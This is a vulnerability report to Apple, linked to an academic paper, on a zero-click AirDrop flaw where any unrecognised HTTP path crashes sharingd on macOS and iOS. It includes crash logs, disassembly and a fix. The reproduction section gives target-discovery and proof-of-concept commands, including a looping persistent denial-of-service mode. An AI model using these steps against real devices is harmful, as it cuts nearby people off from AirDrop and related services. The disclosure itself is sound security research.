# Apple Security Report — sharingd Remote DoS via AirDrop (Zero-Click, Zero-Auth)


> **Paper**: *Protocol Prying: Systematic Vulnerability Research in the Apple AirDrop and Android Quick Share Proximity Transfer Protocols*  
> **Venue**: WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)  
> **Authors**: Arash Ale Ebrahim, Nils Ole Tippenhauer

---

**Date**: February 23, 2026  
**Reporter**: Arash  
**Severity**: HIGH  
**Category**: Denial of Service — Remote, Zero-Click, Zero-Auth  
**Product**: macOS & iOS — `/usr/libexec/sharingd`  

---

## 1. Summary

A remote attacker within WiFi proximity (~10–30 meters) can crash the `sharingd` daemon on any Mac or iPhone with AirDrop enabled by sending a single crafted HTTP request over AWDL. **No victim interaction, no authentication, and no software on the target** is required. The attacker can repeat the crash in a loop to **completely block AirDrop** — rendering the target undiscoverable and unable to receive files indefinitely.

The root cause is a Swift `fatalError()` (assertion failure) in `sharingd`'s AirDrop HTTP path router, triggered when the HTTP request path is not one of the 7 hardcoded paths.

**Cross-platform**: Confirmed on macOS 15.7.3, macOS 26.3, iOS 18.x, and iOS 26.3.

---

## 2. Affected Versions

| Platform | Version | Build | Architecture | Status |
|----------|---------|-------|-------------|--------|
| macOS Sequoia | 15.7.3 | 24G419 | Intel x86_64 | **VULNERABLE** — SIGILL (EXC_BAD_INSTRUCTION) |
| macOS Tahoe | 26.3 | 25D125 | Apple Silicon ARM64e | **VULNERABLE** — SIGTRAP (EXC_BREAKPOINT) |
| iOS | 18.x | — | ARM64 (iPhone) | **VULNERABLE** — crash confirmed |
| iOS | 26.3 | — | ARM64 (latest iPhone) | **VULNERABLE** — crash confirmed |
| iOS | 16.7.11 | — | ARM64 (iPhone X) | **NOT vulnerable** — returns HTTP 400 |

The vulnerability affects **both macOS and iOS** on current releases. iOS 16.7.11 (iPhone X, last supported iOS 16 device) appears to have been independently patched — it returns HTTP 400 for unknown paths. However, iOS 18.x and iOS 26.3 are both confirmed vulnerable, indicating either a regression or that the fix was never forward-ported to newer iOS releases.

---

## 3. Vulnerability Details

### Component

- **Binary**: `/usr/libexec/sharingd`
- **Function**: AirDrop HTTP path router
- **Source**: `Network+SFAirDropMessage.swift:139` (from crash symbolication)
- **Port**: 8770/TCP (TLS) on the AWDL0 interface

### Root Cause

`sharingd` implements an AirDrop HTTPS server listening on port 8770 via Apple Wireless Direct Link (AWDL0). The HTTP path router handles exactly 7 paths:

| # | Path | Purpose |
|---|------|---------|
| 1 | `/Discover` | Peer discovery |
| 2 | `/Hello` | Handshake (legacy) |
| 3 | `/Ask` | File transfer request |
| 4 | `/Upload` | File data upload |
| 5 | `/Exchange` | Key exchange |
| 6 | `/IdentityShare` | Identity sharing |
| 7 | `/Error` | Error notification |

The `switch` statement's `default` case calls:

```swift
fatalError("Unhandled Path \(path)")
```

This emits a trap instruction (`ud2` on x86_64, `brk #1` on ARM64) and terminates the process. There is **no input validation before the switch** and **no safe default handler**.

### Why No Authentication Is Needed

AirDrop's TLS server on port 8770 uses a self-signed certificate and accepts connections from any peer on the AWDL0 interface. The path routing code is reached **before** any AirDrop-level authentication (certificate validation, contact matching, or plist parsing). The attacker only needs to:

1. Complete a TLS handshake (with `verify_mode=CERT_NONE` — server accepts any client)
2. Send one HTTP POST with any path not in the above list

### Attack Architecture (No Relay Required)

```
                        WiFi proximity (~10-30m)
                        
[Attacker Mac]          ─── AWDL0 ───          [Target Mac]
 python3 poc.py                                   sharingd
   │                                                 │
   ├─ TLS connect ──► fe80::target%awdl0:8770 ──► accept()
   ├─ POST /Unknown ────────────────────────────► path router
   │                                                 │
   │                                          fatalError()
   │                                          ─── CRASH ───
   │                                                 │
   └─ reconnect (verify crash) ◄─── launchd restarts sharingd
```

The relay (`awdl_relay.py`) is **only** a testing convenience for reproducing the crash over LAN from a remote machine. A real attacker needs **nothing on the target** — just WiFi proximity and the PoC script.

---

## 4. Impact

- **Immediate**: Crash of `sharingd`, disrupting AirDrop, AirPlay, Handoff, Universal Clipboard, Continuity Camera, and all proximity-based sharing services
- **Persistent DoS (verified)**: Attacker in WiFi range can loop the crash (every 2 seconds), **completely blocking AirDrop** — the target becomes undiscoverable and cannot receive files. Tested: **0/6 connection attempts succeeded** during active DoS loop; **10/10 succeeded** after loop stopped.
- **Cross-platform**: Confirmed on macOS (Intel + Apple Silicon) AND iOS (18.x + 26.3)
- **Zero interaction**: Target user does not need to accept any prompt, open any app, or perform any action. AirDrop merely needs to be enabled (default: "Contacts Only")
- **Zero software on target**: No relay, no agent, no implant required
- **Discoverable target**: Target's AWDL0 link-local IPv6 address is broadcast via Bonjour/mDNS `_airdrop._tcp` service — no target cooperation needed to find the address
- **launchd auto-restart**: `sharingd` is restarted by `launchd` after the crash (~2 seconds), but the attacker crashes it again immediately, creating a permanent DoS loop
- **Multi-platform**: macOS 15.7.3, macOS 26.3, iOS 18.x, iOS 26.3 all confirmed vulnerable

### Persistent DoS — Measured Impact

During a live test against an iPhone running iOS 26.3 (February 23, 2026):

```
# DoS loop running: --loop --interval 2
=== AirDrop Discovery during active DoS ===
  Attempt 1: FAILED - [Errno 61] Connection refused
  Attempt 2: FAILED - [Errno 61] Connection refused
  Attempt 3: FAILED - [Errno 61] Connection refused
  Attempt 4: FAILED - [Errno 61] Connection refused
  Attempt 5: FAILED - [Errno 61] Connection refused
  Attempt 6: FAILED - [Errno 61] Connection refused
Service availability: 0/6 — COMPLETE DENIAL OF SERVICE

# After DoS loop stopped:
=== AirDrop Discovery after DoS stopped ===
  Attempt 1: HTTP/1.1 200 OK
  Attempt 2: HTTP/1.1 200 OK
  ...
  Attempt 10: HTTP/1.1 200 OK
Service availability: 10/10 — full recovery
```

During the DoS loop, the target device is **completely invisible** to other AirDrop users. No device can discover or send files to the target. The attack persists as long as the attacker remains in WiFi range.

### CVSS 3.1 Assessment

| Metric | Value | Justification |
|--------|-------|---------------|
| Attack Vector | Adjacent Network | AWDL requires WiFi proximity (~10-30m) |
| Attack Complexity | Low | Single HTTP request, no preconditions |
| Privileges Required | None | No authentication needed |
| User Interaction | None | Zero-click — no victim interaction |
| Scope | Unchanged | Affects only sharingd and its dependent services |
| Confidentiality | None | No data disclosure |
| Integrity | None | No data modification |
| Availability | High | Complete denial of sharing services |

**CVSS 3.1 Score**: **6.5** (Medium) — `AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`

---

## 5. Steps to Reproduce

### Prerequisites

- **Target**: Any Mac running macOS 15.7.3+ or macOS 26.x with AirDrop enabled (default "Contacts Only" is sufficient)
- **Attacker**: A Mac within WiFi/AWDL proximity (~10–30 meters)
- **Software**: Python 3 (stdlib only — `ssl`, `socket`, `plistlib`). Zero third-party dependencies.
- **Privileges**: `sudo` on attacker Mac (required for `SO_RECV_ANYIF` socket option)
- **No software or access on the target is required**

### Reproduction

**Step 1** — On the **target** Mac, ensure AirDrop is active. Either:
- Open Finder → click "AirDrop" in the sidebar, or
- System Settings → General → AirDrop → set to "Everyone" or "Contacts Only"

This causes `sharingd` to begin listening on port 8770 via the AWDL0 interface.

**Step 2** — On the **attacker** Mac, determine the target's AWDL0 link-local IPv6 address. This can be discovered passively via Bonjour service browsing:

```bash
dns-sd -B _airdrop._tcp
```

Or, if the address is known (e.g., from network scanning):

```bash
# Example target AWDL0 address
TARGET=fe80::cc44:fff:fefc:e24
```

**Step 3** — Run the PoC from the attacker Mac:

```bash
# Single crash:
sudo python3 poc_sharingd_unhandled_path.py --target $TARGET --port 8770

# Persistent DoS (repeated crash loop):
sudo python3 poc_sharingd_unhandled_path.py --target $TARGET --port 8770 --loop --interval 3
```

**Step 4** — Verify the crash on the target Mac:
- Open Console.app → User Reports, or
- Check `~/Library/Logs/DiagnosticReports/` for a new `sharingd-*.ips` crash report

### Expected Result

`sharingd` should return an HTTP error response (400 or 404) for unrecognized paths and continue operating normally. This is how iOS 16.7.11 behaves.

### Actual Result

`sharingd` calls `fatalError("Unhandled Path /Unknown")`, which triggers a trap instruction and terminates the process:

- **x86_64** (Intel): `ud2` → `EXC_BAD_INSTRUCTION` / `SIGILL` (signal 4)
- **ARM64e** (Apple Silicon): `brk #1` → `EXC_BREAKPOINT` / `SIGTRAP` (signal 5)

---

## 6. Crash Evidence

### macOS 26.3 (25D125) — Apple Silicon ARM64e (February 23, 2026)

```
Process:        sharingd [1044]
Path:           /usr/libexec/sharingd
Version:        2094.40.71
OS Version:     macOS 26.3 (25D125)
Hardware:       Mac16,8 (Apple M4 Pro)

Exception Type: EXC_BREAKPOINT (SIGTRAP)
Exception Codes: 0x0000000000000001, 0x00000001a8c5f9d4
Termination:    Trace/BPT trap: 5

Thread 3 Crashed (com.apple.root.default-qos.cooperative):
0   libswiftCore.dylib    _assertionFailure(_:_:file:line:flags:) + 176
1   sharingd              + 5358744    [Network+SFAirDropMessage.swift:139]
2   sharingd              + 2715400
3   sharingd              + 4252441
4   sharingd              + 4022449
5   sharingd              + 1897661
6   sharingd              + 4123269
7   sharingd              + 1899053
8   libswift_Concurrency  completeTaskWithClosure + 1
```

**UUID**: `cf042588-89ed-32b0-b9d8-33c0ef8a398e`  
**Crash File**: `sharingd-2026-02-23-130126.ips`

### macOS 15.7.3 (24G419) — Intel x86_64 (February 18, 2026)

```
Process:        sharingd [18995]
Path:           /usr/libexec/sharingd
Version:        2071.22.2
OS Version:     macOS 15.7.3 (24G419)
Hardware:       MacBookPro15,1 (Intel)

Exception Type: EXC_BAD_INSTRUCTION (SIGILL)
Exception Codes: 0x0000000000000001, 0x0000000000000000
Termination:    Illegal instruction: 4

Thread 3 Crashed:
0   libswiftCore.dylib    swift_runtime_fatalError (ud2 instruction)
1   sharingd              0x100495c5f  [Network+SFAirDropMessage.swift:139]
2   sharingd              + 0x263cb0
3   sharingd              + 0x3a47e1
4   sharingd              + 0x386cf1
5   sharingd              + 0x1f69b1
6   sharingd              + 0x244fc1
7   sharingd              + 0x2088d1
```

**UUID**: `a56e1a3a-af98-390d-84e3-3499242f435e`  
**Crash File**: `sharingd-2026-02-18-162812.ips`

### iOS 26.3 — iPhone (latest) — VULNERABLE (February 23, 2026)

```
Target:  iPhone (latest), iOS 26.3
AWDL0:   fe80::403b:6dff:fe7f:7d86
Attack:  Direct AWDL from Mac (M4 Pro, macOS 26.3)

[*] Step 1: Verifying target with POST /Discover ...
[*]   /Discover response: HTTP/1.1 200 OK
[*] Step 2: Sending crash payload POST /Unknown ...
[+] TLS connection established (TLSv1.3)
[*] No response (connection reset — likely crashed)
[*] Step 3: Verifying crash (reconnect test) ...
[+] *** CRASH CONFIRMED! ***
[+] sharingd restarted (new TLS session accepted)
```

### iOS 18.x — iPhone — VULNERABLE (February 23, 2026)

```
Target:  iPhone, iOS 18.x
AWDL0:   fe80::d47e:37ff:fed9:a6cf
Attack:  Direct AWDL from Mac (M4 Pro, macOS 26.3)
Result:  CRASH CONFIRMED (2 consecutive tests)
```

### iOS 16.7.11 (iPhone X) — NOT Vulnerable

| Path | macOS/iOS 18+/iOS 26 (vulnerable) | iOS 16.7.11 |
|------|-----------------------------------|-------------|
| `/Discover` | HTTP 200 OK | HTTP 200 OK |
| `/Unknown` | **CRASH** (fatalError) | HTTP 400 Bad Request |
| `/FUZZ` | **CRASH** | HTTP 400 Bad Request |
| `/` | **CRASH** | HTTP 400 Bad Request |
| `/x` | **CRASH** | HTTP 400 Bad Request |

---

## 7. Suggested Fix

Replace `fatalError()` with a safe HTTP error response in the path router's `default` case:

```swift
// CURRENT (vulnerable):
default:
    fatalError("Unhandled Path \(path)")

// SUGGESTED FIX:
default:
    let response = HTTPURLResponse(/* 400 Bad Request */)
    connection.send(response)
    connection.cancel()
    os_log(.error, "AirDrop: unknown path received: %{public}@", path)
```

This matches the behavior already present in iOS 16.7.11, which returns HTTP 400 for unknown paths without crashing.

---

## 8. Binary Root Cause Analysis

Detailed disassembly analysis of the crash site in `sharingd` (arm64e, version 2094.40.71, UUID `cf042588-89ed-32b0-b9d8-33c0ef8a398e`):

### Crash Instruction

```asm
; Network+SFAirDropMessage.swift:139 — fatalError("Unhandled Path " + path)
0x10051c494:  bl   _$ss17_assertionFailure...  ; ← CRASH (noreturn)
0x10051c498:  add  sp, sp, #0x10               ; imageOffset in crash report
0x10051c49c:  brk  #0x1                         ; ARM64 trap (SIGTRAP)
```

The crash occurs at `imageOffset 0x51c494` (TEXT base `0x100000000`). The return address `0x51c498` appears in the crash report because `bl` pushes the next instruction as return address before entering the noreturn `_assertionFailure`.

### Path Router Switch Table

The switch statement at `0x10051b860` – `0x10051c49c` performs sequential Swift small string comparisons:

| # | Path | Comparison Address | Low Register | High Register | Tag |
|---|------|-------------------|-------------|--------------|-----|
| 1 | `/Discover` | `0x10051baec` | `0x65766f637369442f` | `0xe900000000000072` | `0xe9` (len 9) |
| 2 | `/Hello` | `0x10051bb78` | `0x006f6c6c65482f` | `0xe600000000000000` | `0xe6` (len 6) |
| 3 | `/Ask` | `0x10051bc68` | `0x0000006b73412f` | `0xe400000000000000` | `0xe4` (len 4) |
| 4 | `/Upload` | `0x10051bd48` | `0x0064616f6c70552f` | `0xe700000000000000` | `0xe7` (len 7) |
| 5 | `/Exchange` | `0x10051be28` | `0x676e61686378452f` | `0xe900000000000065` | `0xe9` (len 9) |
| 6 | `/IdentityShare` | `0x10051c2a0` | `0x7469746e6564492f` | `0xee00657261685379` | `0xee` (len 14) |
| 7 | `/Error` | `0x10051c328` | `0x00726f7272452f` | `0xe600000000000000` | `0xe6` (len 6) |

If none of the 7 paths match, execution falls through to `0x10051c430` where the error message "Unhandled Path " is constructed, the attacker-supplied path is appended via `String.append()`, and `fatalError()` is called.

Full binary analysis with reproducible commands is documented in `ROOT-CAUSE-ANALYSIS.md`.

---

## 9. Attachments

| File | Description |
|------|-------------|
| `poc_sharingd_unhandled_path.py` | Standalone PoC — Python 3, stdlib only, zero dependencies. Includes 3-step crash verification (verify → crash → confirm). |
| `ROOT-CAUSE-ANALYSIS.md` | Detailed binary disassembly analysis with exact offsets, all 7 decoded paths, and reproducible commands |
| `sharingd-2026-02-23-130126-macOS26.3.ips` | Crash report — macOS 26.3 (25D125), ARM64e, EXC_BREAKPOINT/SIGTRAP |
| `sharingd-2026-02-18-162812.ips` | Crash report — macOS 15.7.3 (24G419), Intel x86_64, EXC_BAD_INSTRUCTION/SIGILL |
| `sharingd-2026-02-18-162432.ips` | Crash report — direct AWDL cross-machine attack |
| `sharingd-2026-02-18-160623.ips` | Crash report — initial direct AWDL proof |
| `sharingd-2026-02-18-155815.ips` | Crash report — relay-based remote attack |

---

## 10. Disclosure Timeline

| Date | Event |
|------|-------|
| 2026-02-17 | Discovered by automated coverage-guided AirDrop fuzzer |
| 2026-02-18 | Root cause analysis, PoC developed, cross-machine AWDL attack confirmed |
| 2026-02-18 | Verified NOT exploitable on iOS 16.7.11 (returns HTTP 400) |
| 2026-02-23 | Confirmed on macOS 26.3 (25D125) ARM64e — still vulnerable |
| 2026-02-23 | Confirmed on iOS 18.x — **iOS is also vulnerable** |
| 2026-02-23 | Confirmed on iOS 26.3 (latest) — **still vulnerable** |
| 2026-02-23 | Persistent DoS verified: 0/6 connections during loop, 10/10 after |
| 2026-02-23 | Report submitted to Apple Product Security |

---

## 11. FAQ

**Q: Does the attacker need any software installed on the target?**  
A: No. The attack is entirely remote over AWDL. No relay, no agent, no SSH access, no prior compromise of the target.

**Q: Does the target user need to do anything?**  
A: No. This is zero-click. AirDrop simply needs to be enabled (the default "Contacts Only" setting is sufficient).

**Q: Can an attacker discover the target address automatically?**  
A: Yes. The target's AWDL0 link-local IPv6 address is broadcast via Bonjour/mDNS `_airdrop._tcp` service. No target cooperation is needed.

**Q: Is iOS affected?**  
A: **Yes.** iOS 18.x and iOS 26.3 are both confirmed vulnerable — sharingd crashes identically. Only iOS 16.7.11 (iPhone X) is NOT affected, as it returns HTTP 400 Bad Request. This means the fix in iOS 16 was either not forward-ported to iOS 17+ or was regressed.

**Q: Can this be escalated beyond DoS?**  
A: The current vulnerability is limited to denial of service. However, the `fatalError()` path-string concatenation (`"Unhandled Path " + attacker_path`) processes attacker-controlled input, and further analysis of the Swift runtime behavior under crafted Unicode paths has not been exhausted. The primary risk is DoS.

**Q: How effective is the persistent DoS?**  
A: With `--loop --interval 2`, the target's AirDrop is **100% unavailable**. In testing, 0 out of 6 connection attempts succeeded during the loop. The target device is completely invisible to other AirDrop users — no one can discover or send files to it. Service recovers fully within seconds after the attacker stops.

**Q: Does this affect iPhones too?**  
A: Yes. Confirmed on iOS 18.x and iOS 26.3. An attacker in a coffee shop, airport, or office can persistently crash AirDrop on every nearby iPhone and Mac simultaneously with separate PoC instances.
